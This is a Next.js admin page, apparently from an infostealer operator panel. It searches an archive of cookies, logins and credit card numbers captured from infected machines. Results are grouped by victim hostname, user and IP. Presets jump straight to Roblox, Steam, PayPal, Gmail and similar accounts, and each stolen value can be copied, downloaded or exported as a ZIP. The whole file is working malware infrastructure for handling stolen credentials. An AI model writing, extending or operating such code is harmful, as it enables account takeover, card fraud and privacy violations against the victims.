import Link from "next/link";
import { ArrowUpRight, Download, Search } from "lucide-react";
import { requireStaff } from "@/lib/auth-helpers";
import { db } from "@/lib/db";
import { operatorId } from "@/lib/operator";
import { Badge } from "@/components/ui/badge";
import { Button } from "@/components/ui/button";
import { Card } from "@/components/ui/card";
import { EmptyState } from "@/components/ui/empty-state";
import { CopyText } from "@/components/shared/copy-text";
import { cn, timeAgo } from "@/lib/utils";

export const metadata = { title: "Checker" };
export const dynamic = "force-dynamic";

/** Presets that matter in practice — one click searches the whole archive for them. */
const PRESETS = [
  "roblox",
  "steam",
  "discord",
  "netflix",
  "spotify",
  "paypal",
  "amazon",
  "microsoft",
  "epicgames",
  "battlenet",
  "xboxlive",
  "rockstargames",
  "gmail",
  "instagram",
  "tiktok",
];

const HIT_LIMIT = 400;

export default async function CheckerPage({
  searchParams,
}: {
  searchParams: Promise<{ q?: string; kind?: string }>;
}) {
  await requireStaff();
  const ownerId = await operatorId();
  const { q: rawQ, kind: rawKind } = await searchParams;
  const q = (rawQ ?? "").trim().slice(0, 60);
  const kind = rawKind === "logins" ? "logins" : rawKind === "all" ? "all" : "cookies";

  const like = q.toLowerCase();

  const rows = q
    ? await db.logEntry.findMany({
        where: {
          ownerId,
          ...(kind === "logins" ? { category: { in: ["passwords", "creditcards"] } } : {}),
          ...(kind === "cookies" ? { category: "cookies" } : {}),
          OR: [
            { data: { path: ["domain"], string_contains: like } },
            { data: { path: ["url"], string_contains: like } },
            { data: { path: ["name"], string_contains: like } },
            { data: { path: ["username"], string_contains: like } },
            { data: { path: ["number"], string_contains: q } },
          ],
        },
        include: { session: { select: { id: true, hostname: true, user: true, ip: true } } },
        orderBy: { createdAt: "desc" },
        take: HIT_LIMIT,
      })
    : [];

  // Group per machine so an account list reads like the cookie folder does.
  const groups = new Map<string, typeof rows>();
  for (const row of rows) {
    const key = row.sessionId;
    const list = groups.get(key) ?? [];
    list.push(row);
    groups.set(key, list);
  }

  return (
    <div className="mx-auto max-w-[1200px]">
      <div className="mb-4">
        <div className="mb-1 text-[10px] font-semibold uppercase tracking-[0.16em] text-faint">
          Archive search
        </div>
        <h1 className="text-[28px] font-bold tracking-[-0.03em] sm:text-[34px]">Checker</h1>
        <p className="mt-1 text-[11.5px] text-muted">
          Search every captured domain, login and card. Roblox, Steam, Netflix, PayPal &amp; friends
          are one click away.
        </p>
      </div>

      <Card className="p-3">
        <form action="/admin/checker" className="flex flex-wrap items-center gap-2">
          <input type="hidden" name="kind" value={kind} />
          <div className="relative min-w-[220px] flex-1">
            <Search className="pointer-events-none absolute left-3 top-1/2 size-3.5 -translate-y-1/2 text-faint" />
            <input
              name="q"
              defaultValue={q}
              placeholder="roblox.com · steamcommunity.com · iban…"
              className="field h-9 w-full pl-9 text-[12px]"
            />
          </div>
          <div className="flex h-9 items-center gap-1 rounded-input border border-border p-0.5">
            {[
              ["cookies", "Cookies"],
              ["logins", "Logins"],
              ["all", "Alles"],
            ].map(([value, label]) => (
              <Link
                key={value}
                href={`/admin/checker?kind=${value}${q ? `&q=${encodeURIComponent(q)}` : ""}`}
                className={cn(
                  "rounded-md px-2.5 py-1 text-[10.5px]",
                  kind === value ? "bg-white/10 text-ink" : "text-muted hover:text-ink",
                )}
              >
                {label}
              </Link>
            ))}
          </div>
          <Button type="submit" variant="primary" size="sm" className="h-9">
            <Search className="size-3.5" /> Suchen
          </Button>
          {q ? (
            <Button asChild variant="outline" size="sm" className="h-9">
              <a href={`/api/export/all?q=${encodeURIComponent(q)}`}>
                <Download className="size-3.5" /> Treffer als ZIP
              </a>
            </Button>
          ) : null}
        </form>
        <div className="mt-2 flex flex-wrap gap-1">
          {PRESETS.map((preset) => (
            <Link
              key={preset}
              href={`/admin/checker?q=${preset}&kind=${kind}`}
              className={cn(
                "rounded-full border px-2.5 py-1 text-[10px]",
                like === preset
                  ? "border-emerald/40 bg-emerald/10 text-emerald"
                  : "border-border text-muted hover:border-white/15 hover:text-ink",
              )}
            >
              {preset}
            </Link>
          ))}
        </div>
      </Card>

      {!q ? (
        <Card className="mt-3">
          <EmptyState
            icon={Search}
            title="Was suchst du?"
            description="Domain, Login oder Kartennummer eingeben — oder einen der Vorschläge oben antippen."
          />
        </Card>
      ) : rows.length === 0 ? (
        <Card className="mt-3">
          <EmptyState
            icon={Search}
            title={`Nichts für „${q}“ gefunden`}
            description="Kein Client hat diese Domain bisher gemeldet. Anderer Suchbegriff?"
          />
        </Card>
      ) : (
        <div className="mt-3 space-y-3">
          <div className="flex flex-wrap items-center gap-2 text-[10.5px] text-muted">
            <span className="rounded-full border border-emerald/25 bg-emerald/10 px-2 py-0.5 text-emerald">
              {rows.length} Treffer
            </span>
            <span>{groups.size} Clients</span>
            <span className="text-faint">max. {HIT_LIMIT} Zeilen</span>
          </div>

          {[...groups.entries()].map(([sessionId, list]) => {
            const head = list[0].session;
            return (
              <Card key={sessionId} className="overflow-hidden">
                <div className="flex flex-wrap items-center gap-2 border-b border-border px-4 py-2.5">
                  <Link
                    href={`/clients/${sessionId}`}
                    className="text-[12px] font-semibold hover:text-emerald"
                  >
                    {head.hostname}
                  </Link>
                  <span className="font-mono text-[9.5px] text-faint">
                    {head.user} · {head.ip}
                  </span>
                  <Badge variant="outline" className="ml-auto normal-case">
                    {list.length}
                  </Badge>
                  <Button asChild variant="ghost" size="icon-sm" title="Kunde öffnen">
                    <Link href={`/clients/${sessionId}`}>
                      <ArrowUpRight />
                    </Link>
                  </Button>
                </div>
                <table className="table-dense w-full">
                  <tbody>
                    {list.slice(0, 40).map((row) => {
                      const d = row.data as Record<string, string>;
                      return (
                        <tr key={row.id}>
                          <td className="w-[190px] max-w-[190px] truncate text-[10.5px] text-muted">
                            {d.domain ?? d.url ?? "—"}
                          </td>
                          <td className="w-[130px] max-w-[130px] truncate text-[10.5px]">
                            {d.name ?? d.username ?? d.brand ?? "—"}
                          </td>
                          <td className="max-w-[380px] truncate font-mono text-[10px] text-emerald/80">
                            {d.value ?? d.password ?? d.number ?? ""}
                          </td>
                          <td className="w-8">
                            <CopyText value={String(d.value ?? d.password ?? d.number ?? "")} label="Copy" />
                          </td>
                          <td className="w-[80px] whitespace-nowrap text-[9px] text-faint">
                            {timeAgo(row.createdAt)}
                          </td>
                          <td className="w-8">
                            <Button asChild variant="ghost" size="icon-sm" title="Zeile laden">
                              <a href={`/api/logs/${row.id}/download`}>
                                <Download />
                              </a>
                            </Button>
                          </td>
                        </tr>
                      );
                    })}
                  </tbody>
                </table>
                {list.length > 40 ? (
                  <div className="border-t border-border px-4 py-1.5 text-[9.5px] text-faint">
                    +{list.length - 40} weitere — vollständig über den Client-Download
                  </div>
                ) : null}
              </Card>
            );
          })}
        </div>
      )}
    </div>
  );
}
